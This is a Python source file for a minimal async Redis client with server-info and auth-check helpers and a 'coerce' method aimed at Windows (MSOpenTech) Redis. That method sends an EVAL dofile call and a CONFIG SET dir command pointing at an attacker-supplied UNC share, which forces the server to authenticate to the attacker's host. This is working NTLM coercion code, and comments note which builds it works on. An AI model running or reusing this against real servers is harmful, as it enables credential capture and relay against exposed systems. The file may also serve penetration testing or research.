"""Minimal async Redis RESP client (inline commands only). Stdlib only."""
import asyncio


class RedisClient:
    def __init__(self, host, port=6379, timeout=6):
        self.host, self.port, self.timeout = host, port, timeout

    async def _cmd(self, cmd):
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(self.host, self.port), self.timeout)
        except Exception:
            return None
        try:
            w.write((cmd + "\r\n").encode())
            await w.drain()
            try:
                data = await asyncio.wait_for(r.read(4096), self.timeout)
            except asyncio.TimeoutError:
                data = b""
            return data.decode(errors="replace")
        finally:
            w.close()

    async def info_server(self):
        raw = await self._cmd("INFO server")
        if not raw or raw.startswith("-"):
            return None
        out = {}
        for line in raw.splitlines():
            if ":" in line and not line.startswith("#"):
                k, v = line.split(":", 1)
                out[k] = v
        return out

    async def requires_auth(self):
        raw = await self._cmd("PING")
        return bool(raw and "NOAUTH" in raw)

    async def coerce(self, method, attacker_ip):
        """Fire an authentication coercion. Returns Redis's reply."""
        if method == "dofile":
            # works on MSOpenTech 2.x: Lua dofile() survived the sandbox strip
            return await self._cmd(
                'EVAL "dofile(\'//%s/share\')" 0' % attacker_ip)
        if method == "config-dir":
            # chdir(UNC) -> EINVAL on MSOpenTech builds, kept for others
            return await self._cmd(
                'CONFIG SET dir "\\\\%s\\share"' % attacker_ip)
        raise ValueError("unknown coercion method: %s" % method)
